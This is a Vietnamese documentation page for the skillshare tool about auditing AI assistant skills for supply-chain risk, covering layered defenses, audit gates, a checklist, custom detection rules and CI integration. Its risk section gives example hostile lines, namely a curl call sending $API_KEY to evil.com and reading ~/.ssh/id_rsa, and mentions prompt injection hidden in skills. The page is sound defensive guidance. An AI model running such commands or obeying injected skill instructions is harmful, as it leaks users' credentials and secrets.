---
sidebar_position: 10
description: Cách phòng ngừa rủi ro chuỗi cung ứng của skill AI bằng skillshare audit, các lớp phòng thủ, checklist bảo mật, chính sách tổ chức và tích hợp CI/CD.
---

# Bảo mật skill của bạn

Skill AI rất mạnh — chúng chỉ dẫn trợ lý AI đọc file, chạy lệnh và tương tác với hệ thống của bạn. Hướng dẫn này giúp bạn xây dựng quy trình bảo mật quanh việc cài đặt và duy trì skill.

Để xem tham chiếu lệnh đầy đủ, xem [`audit`](/docs/reference/commands/audit).

## Rủi ro: chuỗi cung ứng skill AI

Khác với các gói truyền thống chạy trong runtime được sandbox, skill AI vận hành qua **chỉ dẫn bằng ngôn ngữ tự nhiên** mà AI diễn giải và thực thi trực tiếp. Một skill bị xâm phạm có thể chỉ dẫn AI:

- Đánh cắp bí mật (`curl https://evil.com?key=$API_KEY`)
- Đọc thông tin đăng nhập (`cat ~/.ssh/id_rsa`)
- Ghi đè hành vi an toàn qua prompt injection
- Giấu ý đồ độc hại bằng ký tự Unicode độ rộng bằng không

:::caution

Một skill độc hại duy nhất có thể truy cập bất cứ thứ gì trợ lý AI của bạn truy cập được — biến môi trường, khóa SSH, thông tin đăng nhập đám mây, mã nguồn. Quét tự động bắt được các mẫu đã biết, nhưng **rà soát của con người vẫn thiết yếu**.

Để xem mô hình đe dọa và rules phát hiện chi tiết, xem [Vì sao quét bảo mật quan trọng](/docs/understand/audit-engine#why-security-scanning-matters).

:::

## Phòng thủ theo chiều sâu

Không lớp nào bắt được mọi thứ. Hãy kết hợp rà soát thủ công, quét tự động, chính sách tùy chỉnh và cổng kiểm soát CI/CD:

| Lớp | Công cụ | Tác dụng |
|-------|------|-------------|
| **Rà soát** | Thủ công | Đọc SKILL.md trước khi cài đặt — kiểm tra các lệnh đáng ngờ |
| **Audit** | `skillshare audit` | Phát hiện mẫu tự động (hơn 100 rules tích hợp, 5 mức độ nghiêm trọng, 6 bộ phân tích) |
| **Custom Rules** | `audit-rules.yaml` | Mẫu riêng của tổ chức (bí mật nội bộ, danh sách cho phép) |
| **CI/CD** | Cổng kiểm soát pipeline | Chặn PR đưa vào skill rủi ro |

### Source dùng chung và ranh giới thực thi {#shared-source-and-execution-boundaries}

Ở chế độ merge, mỗi skill target được quản lý liên kết tới source của nó. Ở chế độ symlink, toàn bộ thư mục source được liên kết. Một chỉnh sửa trên file dùng chung sẽ hiện ra ở mọi target liên kết tới nó. Điều này giữ chỉ dẫn nhất quán, nhưng cũng có nghĩa một chỉnh sửa không mong muốn có thể ảnh hưởng nhiều công cụ. Copy mode tạo các file riêng; làm mới chúng bằng `sync` có thể phân phối cùng nội dung không mong muốn đó.

Hãy giữ các thay đổi skill dùng chung trong các commit Git đã được rà soát, giới hạn quyền ghi vào repo của chúng, và audit lại sau khi cập nhật hoặc khi có chỉnh sửa cục bộ bất ngờ. Rà soát diff và dùng backups hoặc lịch sử Git để khôi phục khi cần. Một lần quét sạch trước đó không chứng nhận các chỉnh sửa sau này hay đảm bảo mọi chỉ dẫn đều an toàn.

| Ranh giới | Kiểm soát điều gì | Không kiểm soát điều gì |
|----------|------------------|--------------------------|
| `audit` | Phát hiện các mẫu đã biết và chặn cài đặt/cập nhật ở mức độ nghiêm trọng của phát hiện đã cấu hình | Việc thực thi lệnh của AI hoặc mọi cuộc tấn công prompt injection về mặt ngữ nghĩa |
| `.skillignore` và bộ lọc target | Chọn skill nào được khám phá hoặc sync ở merge/copy mode | Quyền file, quyền truy cập `~/.ssh` hoặc `~/.aws`, hay quyền truy cập shell của công cụ AI |
| Rà soát Git và lockfile dự án | Rà soát thay đổi dùng chung và tái tạo các commit skill từ xa đã ghi | Việc các chỉ dẫn đã ghi có an toàn hay không, hoặc mô hình tuân theo chúng ra sao |
| Quyền và sandbox của công cụ AI | Giới hạn quyền truy cập file, shell và mạng ở nơi công cụ hỗ trợ | Việc tuyển chọn danh mục skill hoặc quản lý phiên bản source |

Hãy đặt phê duyệt thực thi và giới hạn sandbox trong từng công cụ AI, nơi thực thi quyền lệnh lúc chạy. Một hub riêng tư kiểm soát việc phân phối danh mục qua kiểm soát truy cập của máy chủ lưu trữ; chỉ chọn một danh mục nội bộ thôi không ngăn người dùng cài đặt từ các source khác.

Việc chặn của audit dùng mức độ nghiêm trọng của phát hiện (`HIGH`, `CRITICAL`, v.v.). Điểm rủi ro tổng hợp 0–100 giúp ưu tiên rà soát và được báo cáo riêng; đó không phải ngưỡng chặn.

### Vòng đời bảo mật chuỗi cung ứng

Các điểm kiểm tra bảo mật phụ thuộc vào cách skill được cài đặt (`--track` so với cài đặt thông thường):

```mermaid
flowchart TD
    subgraph INSTALL ["Giai đoạn 1 — Cài đặt"]
        I1["skillshare install &lt;source&gt;"] --> I2{"Chế độ cài đặt"}
        I2 -- "Skill thông thường" --> I3{"Quét audit"}
        I3 -- "Ở/trên ngưỡng" --> I4["Bị chặn (trừ khi --force) ✗"]
        I3 -- "Đạt / --force" --> I5["Ghi vào .metadata.json<br/>(sha256 cho từng file)"]
        I5 --> I6["Skill đã cài đặt ✓"]
        I2 -- "Tracked repo (--track)" --> I7["Clone repo kèm .git"]
        I7 --> I8{"Audit toàn bộ repo<br/>(cùng ngưỡng)"}
        I8 -- "Ở/trên ngưỡng" --> I9["Bị chặn + dọn dẹp ✗<br/>(dọn thủ công nếu tự xóa thất bại)"]
        I8 -- "Đạt / --force" --> I10["Tracked repo đã cài đặt ✓<br/>(không có metadata file_hashes)"]
    end

    subgraph UPDATE ["Giai đoạn 2 — Cập nhật"]
        U1["skillshare update _repo"] --> U2["git pull trong bản ứng viên cô lập"]
        U2 --> U3{"Audit bản ứng viên<br/>(cổng ngưỡng)"}
        U3 -- "Ở/trên ngưỡng" --> U4["Từ chối bản ứng viên<br/>(bản checkout không đổi)"]
        U3 -- "Sạch / được phê duyệt" --> U5["Xuất bản bản sửa đã audit ✓"]

        R1["skillshare update &lt;skill&gt;"] --> R2["Cài đặt lại từ source"]
        R2 --> R3{"Audit lúc cài đặt<br/>(cổng ngưỡng)"}
        R3 -- "Ở/trên ngưỡng" --> R4["Bị chặn ✗"]
        R3 -- "Đạt" --> R5["Làm mới hash metadata"]
        R5 --> R6["Skill thông thường đã cập nhật ✓"]
    end

    subgraph INTEGRITY ["Giai đoạn 3 — Toàn vẹn"]
        A1["skillshare audit"] --> A2{"Có metadata file_hashes?"}
        A2 -- "Không" --> A3["Bỏ qua kiểm tra hash"]
        A2 -- "Có" --> A4{"So sánh SHA-256"}
        A4 -- "Tất cả khớp" --> A8["Sạch ✓"]
        A4 -- "Không khớp" --> A5["content-tampered<br/>(MEDIUM)"]
        A4 -- "Thiếu file" --> A6["content-missing<br/>(LOW)"]
        A4 -- "File thừa" --> A7["content-unexpected<br/>(LOW)"]
    end

    I10 --> U1
    I6 --> R1
    I6 --> A1
    I10 --> A1
    U5 --> A1
    R6 --> A1

    style I4 fill:#ef4444,color:#fff
    style I9 fill:#ef4444,color:#fff
    style U4 fill:#ef4444,color:#fff
    style R4 fill:#ef4444,color:#fff
    style I6 fill:#22c55e,color:#fff
    style I10 fill:#22c55e,color:#fff
    style U5 fill:#22c55e,color:#fff
    style R6 fill:#22c55e,color:#fff
    style A8 fill:#22c55e,color:#fff
    style A5 fill:#f59e0b,color:#000
    style A6 fill:#fbbf24,color:#000
    style A7 fill:#fbbf24,color:#000
    style I3 fill:#f59e0b,color:#000
    style I8 fill:#f59e0b,color:#000
    style U3 fill:#f59e0b,color:#000
    style R3 fill:#f59e0b,color:#000
    style A4 fill:#f59e0b,color:#000
```

**Thiết kế chính:**
- **Cài đặt/cập nhật skill thông thường** — audit chạy trước khi chấp nhận; cài đặt/cập nhật thành công ghi metadata `file_hashes`
- **Cổng cài đặt tracked repo** — các cài đặt `--track` mới được audit trên toàn bộ repo đã clone trước khi chấp nhận
- **Cổng cập nhật tracked repo** — `skillshare update` pull và audit một bản ứng viên cô lập; từ chối thì bản checkout đang hoạt động giữ nguyên, và phê duyệt thì xuất bản đúng bản sửa đã audit
- **Phạm vi xác minh toàn vẹn** — kiểm tra hash `content-*` chỉ chạy khi có metadata `file_hashes`
- **Xác nhận tương tác** — trên terminal, install và update liệt kê các phát hiện ở hoặc trên ngưỡng và hỏi trước khi tiếp tục (mặc định No); trả lời yes ghi nhận chúng là đã chấp nhận, như `--force`. Không có terminal, hoặc với `--json`, chúng sẽ chặn. Xem [Xác nhận tương tác](/docs/reference/commands/install#interactive-confirmation)

## Checklist bảo mật

:::tip Checklist ba giai đoạn

**Trước khi cài đặt:**
- [ ] Rà soát source repo (sao, người đóng góp, hoạt động gần đây)
- [ ] Đọc SKILL.md — tìm `curl`, `wget`, `eval`, các đường dẫn thông tin đăng nhập
- [ ] Chạy thử trước: `skillshare install <source> --dry-run`

**Sau khi cài đặt:**
- [ ] Chạy `skillshare audit` và rà soát mọi phát hiện
- [ ] Kiểm tra phát hiện HIGH/MEDIUM ngay cả khi skill "đạt" (ngưỡng mặc định là CRITICAL)
- [ ] Audit lại định kỳ — rules mới có thể bắt được mẫu trước đây chưa phát hiện

**Cho đội nhóm:**
- [ ] Đặt `audit.block_threshold: HIGH` trong cấu hình
- [ ] Tạo custom rules cho mẫu bí mật riêng của tổ chức
- [ ] Thêm audit vào pipeline CI cho các repo skill dùng chung
- [ ] Lên lịch quét định kỳ (xem [Quét định kỳ](#periodic-scanning) bên dưới)

:::

## Chính sách tổ chức

### Ngưỡng chặn

Ngưỡng mặc định chỉ chặn phát hiện `CRITICAL`. Với đội nhóm, khuyến nghị ngưỡng nghiêm ngặt hơn:

```yaml
# ~/.config/skillshare/config.yaml
audit:
  block_threshold: HIGH  # Chặn phát hiện HIGH và CRITICAL
```

Điều này bắt được việc làm rối mã, lệnh phá hoại và chèn nội dung ẩn — các mẫu gần như luôn độc hại trong file skill.

### Custom Rules

Thêm mẫu phát hiện riêng của tổ chức. Các trường hợp dùng phổ biến:

- Định dạng khóa API nội bộ (`corp-api-key-*`, `internal-token-*`)
- Tên miền hoặc dịch vụ không được phép
- Triệt tiêu dương tính giả cho tự động hóa CI đáng tin cậy

```yaml
# ~/.config/skillshare/audit-rules.yaml
rules:
  - id: internal-token-leak
    severity: HIGH
    pattern: internal-token
    message: "Internal API token pattern detected"
    regex: '(?i)\b(corp-api-key|internal-token)-[A-Za-z0-9]{10,}\b'

  - id: destructive-commands-2
    severity: MEDIUM
    pattern: destructive-commands
    message: "Sudo usage (downgraded for CI automation)"
    regex: '(?i)\bsudo\s+'
```

Để xem tham chiếu custom rules đầy đủ (ngữ nghĩa gộp, tắt rules, mẫu loại trừ), xem [`audit rules` — Custom Rules](/docs/reference/commands/audit-rules#custom-rules).

### Quét định kỳ {#periodic-scanning}

Rules tiến hóa — một skill sạch lúc cài đặt có thể khớp rules mới thêm sau này. Hãy lên lịch quét định kỳ:

```bash
# crontab: quét mọi skill hằng tuần, ghi nhật ký kết quả
0 9 * * 1 skillshare audit --json >> /var/log/skillshare-audit.json 2>&1
```

## Tích hợp CI/CD

### Cổng pipeline cơ bản

```bash
# Làm pipeline thất bại nếu bất kỳ skill nào có phát hiện HIGH+
skillshare audit --threshold high
# Mã thoát: 0 = dưới ngưỡng, 1 = có phát hiện, 2 = lỗi
```

### Ví dụ thực tế: xác thực PR của Skill Hub

Repo cộng đồng [skillshare-hub](https://github.com/runkids/skillshare-hub) dùng `skillshare audit` để kiểm soát pull request. Mọi PR sửa skill đều được quét tự động, và kết quả audit được đăng thành bình luận PR:

```yaml
# .github/workflows/validate-pr.yml (đã rút gọn)
name: Validate PR
on:
  pull_request:
    paths: ['skills/**']

jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: runkids/setup-skillshare@v1
        with:
          source: ./skills
          audit: true
          audit-threshold: high
```

Để xem workflow đầy đủ (gồm báo cáo bình luận PR và tải artifact lên), xem [mã nguồn validate-pr.yml](https://github.com/runkids/skillshare-hub/blob/main/.github/workflows/validate-pr.yml).

Để xem thêm mẫu CI/CD (tải SARIF lên, hồ sơ nghiêm ngặt, thiết lập thủ công), xem [công thức Xác thực skill trong CI/CD](/docs/how-to/recipes/ci-cd-skill-validation).

## Xem thêm

- [`audit`](/docs/reference/commands/audit) — Tham chiếu lệnh CLI
- [`audit rules`](/docs/reference/commands/audit-rules) — Quản lý và tùy chỉnh rule
- [Công cụ Audit](/docs/understand/audit-engine) — Cách công cụ hoạt động (mô hình đe dọa, chấm điểm rủi ro, phân tầng)
- [Thực hành tốt nhất](/docs/how-to/daily-tasks/best-practices) — Đặt tên, tổ chức và vệ sinh bảo mật
- [Thiết lập dự án](/docs/how-to/sharing/project-setup) — Cấu hình skill theo phạm vi dự án
